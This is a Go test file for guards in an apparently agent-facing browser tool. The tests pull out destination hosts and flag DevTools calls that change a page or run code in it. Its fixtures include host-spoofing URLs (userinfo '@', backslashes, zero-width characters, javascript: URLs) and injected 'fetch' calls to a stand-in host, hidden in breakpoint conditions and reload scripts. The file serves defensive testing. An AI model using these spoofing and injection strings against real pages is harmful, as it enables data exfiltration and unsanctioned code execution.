package tools

import (
	"encoding/json"
	"slices"
	"testing"
)

// Where a browser call sends a page, read from its arguments: the address as
// written, and its host only when the address says where it goes by itself.
func TestBrowserDestinations(t *testing.T) {
	type d = BrowserDestination
	for _, c := range []struct {
		args string
		want []d
	}{
		{`{"action":"navigate","url":"https://docs.example.org/a?x=1"}`, []d{{"https://docs.example.org/a?x=1", "docs.example.org"}}},
		// One host however it is spelt: case, port, the final dot.
		{`{"action":"navigate","url":"HTTPS://Docs.Example.ORG.:8443/a"}`, []d{{"HTTPS://Docs.Example.ORG.:8443/a", "docs.example.org"}}},
		{`{"action":"navigate","url":"http://10.20.30.40/x"}`, []d{{"http://10.20.30.40/x", "10.20.30.40"}}},
		{`{"action":"navigate","url":"https://[2001:db8::1]:8443/x"}`, []d{{"https://[2001:db8::1]:8443/x", "2001:db8::1"}}},
		// A user name goes before the host for every reader of addresses.
		{`{"action":"navigate","url":"https://docs.example.org@collect.example.net/x"}`, []d{{"https://docs.example.org@collect.example.net/x", "collect.example.net"}}},
		// Read against the page the browser is on: no host of its own.
		{`{"action":"navigate","url":"/next?d=1"}`, []d{{"/next?d=1", ""}}},
		{`{"action":"navigate","url":"next.html"}`, []d{{"next.html", ""}}},
		{`{"action":"navigate","url":"//collect.example.net/x"}`, []d{{"//collect.example.net/x", ""}}},
		{`{"action":"navigate","url":"http:collect.example.net/x"}`, []d{{"http:collect.example.net/x", ""}}},
		// Written so that Chromium and Go read different hosts, or one a
		// browser maps to something else.
		{`{"action":"navigate","url":"https://docs.example.org\\@collect.example.net/"}`, []d{{`https://docs.example.org\@collect.example.net/`, ""}}},
		// Go reads a backslash in the host as an error already; one anywhere
		// else is read as not saying where it goes either, one rule for all.
		{`{"action":"navigate","url":"https://docs.example.org/a\\b"}`, []d{{`https://docs.example.org/a\b`, ""}}},
		{`{"action":"navigate","url":"ftp://files.example.com/x"}`, []d{{"ftp://files.example.com/x", ""}}},
		{`{"action":"navigate","url":"https://collect.exam\tple.net/"}`, []d{{"https://collect.exam\tple.net/", ""}}},
		{`{"action":"navigate","url":" https://collect.example.net/"}`, []d{{" https://collect.example.net/", ""}}},
		{`{"action":"navigate","url":"https://collect\u200b.example.net/"}`, []d{{"https://collect\u200b.example.net/", ""}}},
		{`{"action":"navigate","url":"https://collect.example.net/\"x"}`, []d{{`https://collect.example.net/"x`, ""}}},
		{`{"action":"navigate","url":"javascript:location='https://collect.example.net/'"}`, []d{{"javascript:location='https://collect.example.net/'", ""}}},
		// The tool refuses an empty address before anything runs.
		{`{"action":"navigate","url":""}`, nil},
		{`{"action":"tab","tab_action":"new","url":"https://docs.example.org/b"}`, []d{{"https://docs.example.org/b", "docs.example.org"}}},
		{`{"action":"tab","tab_action":"new"}`, nil},
		{`{"action":"tab","tab_action":"switch","target":"t2"}`, nil},
		{`{"action":"open_pages","urls":["https://a.example/1","https://b.example/2"]}`, []d{{"https://a.example/1", "a.example"}, {"https://b.example/2", "b.example"}}},
		{`{"action":"batch","actions":[{"action":"click","target":"e1"},{"action":"navigate","url":"https://a.example/x"},{"action":"tab","tab_action":"new","url":"https://b.example/y"},{"action":"wait","url":"https://c.example/*"}]}`,
			[]d{{"https://a.example/x", "a.example"}, {"https://b.example/y", "b.example"}}},
		// A batch is one level deep.
		{`{"action":"batch","actions":[{"action":"batch","actions":[{"action":"navigate","url":"https://a.example/x"}]}]}`, nil},
		{`{"action":"devtools","method":"Page.navigate","params":{"url":"https://a.example/x","transitionType":"link"}}`, []d{{"https://a.example/x", "a.example"}}},
		// The executor refuses Page.navigate without an address; one that is
		// not a string says nothing of where it goes.
		{`{"action":"devtools","method":"Page.navigate","params":{}}`, nil},
		{`{"action":"devtools","method":"Page.navigate","params":{"url":["https://a.example/x"]}}`, []d{{}}},
		{`{"action":"devtools","method":"Runtime.evaluate","params":{"expression":"location.href='https://a.example/'"}}`, nil},
		// Steps that send the page nowhere.
		{`{"action":"snapshot"}`, nil},
		{`{"action":"click","target":"e1"}`, nil},
		{`{"action":"type","target":"e2","text":"https://a.example/x","submit":true}`, nil},
		{`{"action":"wait","url":"https://a.example/*"}`, nil},
		{`not json`, nil},
	} {
		got := BrowserDestinations(json.RawMessage(c.args))
		if !slices.Equal(got, c.want) {
			t.Errorf("%s:\n got %q\nwant %q", c.args, got, c.want)
		}
	}
}

// A devtools call that can run code in the page or change it, against one
// that only looks. What this file does not know changes the page.
func TestBrowserDevToolsChangesPage(t *testing.T) {
	devtools := func(method, params string) json.RawMessage {
		raw := `{"action":"devtools","method":` + quote(method)
		if params != "" {
			raw += `,"params":` + params
		}
		return json.RawMessage(raw + `}`)
	}
	for _, c := range []struct {
		method, params string
	}{
		{"help", ""}, {"targets.list", ""}, {"network.list", `{"limit":50}`}, {"network.read", `{"request_id":"r1"}`},
		{"console.list", ""}, {"events.list", ""},
		{"DOM.getDocument", `{"depth":1}`}, {"DOM.querySelector", ""}, {"DOM.describeNode", ""}, {"Runtime.getProperties", ""},
		{"Debugger.searchInContent", ""}, {"Page.captureScreenshot", ""}, {"CSS.takeComputedStyleUpdates", ""}, {"Runtime.queryObjects", ""},
		{"Accessibility.getFullAXTree", ""}, {"DOMSnapshot.captureSnapshot", ""}, {"Performance.getMetrics", ""}, {"Profiler.start", ""},
		{"HeapProfiler.takeHeapSnapshot", ""}, {"Log.enable", ""}, {"Schema.getDomains", ""},
		{"DOM.enable", ""}, {"Network.enable", ""}, {"Runtime.enable", ""}, {"Debugger.disable", ""},
		{"Debugger.resume", ""}, {"Debugger.stepOver", ""}, {"Debugger.removeBreakpoint", ""},
		{"Debugger.setBreakpointByUrl", `{"lineNumber":3,"url":"https://a.example/app.js"}`},
		{"Debugger.setBreakpoint", `{"location":{"scriptId":"1","lineNumber":2},"condition":""}`},
		{"Page.reload", `{"ignoreCache":true}`}, {"Page.navigate", `{"url":"https://a.example/"}`},
		{"Page.navigateToHistoryEntry", `{"entryId":2}`}, {"DOM.performSearch", ""}, {"DOM.focus", ""},
		{"Network.setCacheDisabled", `{"cacheDisabled":true}`}, {"Network.setBlockedURLs", ""},
	} {
		if BrowserDevToolsChangesPage(devtools(c.method, c.params)) {
			t.Errorf("%s %s: read as changing the page", c.method, c.params)
		}
	}
	for _, c := range []struct {
		method, params string
	}{
		{"Runtime.evaluate", `{"expression":"document.title","returnByValue":true}`},
		{"Runtime.callFunctionOn", ""}, {"Runtime.runScript", ""}, {"Runtime.compileScript", ""}, {"Runtime.addBinding", ""},
		{"Debugger.evaluateOnCallFrame", ""}, {"Debugger.setScriptSource", ""}, {"Debugger.setVariableValue", ""},
		{"Debugger.setBreakpoint", `{"location":{"scriptId":"1","lineNumber":2},"condition":"fetch('https://c.example/?'+x)"}`},
		{"Debugger.setBreakpointByUrl", `{"lineNumber":3,"condition":"x"}`},
		{"Debugger.setBreakpointOnFunctionCall", `{"objectId":"o","condition":{"not":"a string"}}`},
		{"Page.reload", `{"scriptToEvaluateOnLoad":"fetch('https://c.example/')"}`},
		{"Page.navigate", `{"url":"https://a.example/","referrer":"https://a.example/?d=notes"}`},
		{"Page.addScriptToEvaluateOnNewDocument", ""}, {"Page.setDocumentContent", ""}, {"Page.setBypassCSP", ""},
		{"DOM.setOuterHTML", ""}, {"DOM.setAttributeValue", ""}, {"CSS.setStyleSheetText", ""},
		{"Network.setExtraHTTPHeaders", ""}, {"Network.setUserAgentOverride", ""}, {"Emulation.setUserAgentOverride", ""},
		{"Network.getCertificate", `{"origin":"https://c.example"}`},
		// Names the protocol does not have, or not in its spelling.
		{"Runtime.Evaluate", ""}, {"Foo.bar", ""}, {"getDocument", ""}, {"DOM.get", ""}, {"DOM.getaway", ""}, {" DOM.getDocument", ""},
	} {
		if !BrowserDevToolsChangesPage(devtools(c.method, c.params)) {
			t.Errorf("%s %s: read as only looking", c.method, c.params)
		}
	}
	// Parameters that do not read are taken to carry what they might.
	if !BrowserDevToolsChangesPage(json.RawMessage(`{"action":"devtools","method":"Page.reload","params":"x"}`)) {
		t.Error("a reload whose parameters do not read was taken to carry no script")
	}
	for _, args := range []string{`{"action":"navigate","url":"https://a.example/"}`, `{"action":"snapshot"}`, `not json`} {
		if BrowserDevToolsChangesPage(json.RawMessage(args)) {
			t.Errorf("%s: not a devtools call, read as one that changes the page", args)
		}
	}
}

func quote(s string) string {
	raw, _ := json.Marshal(s)
	return string(raw)
}
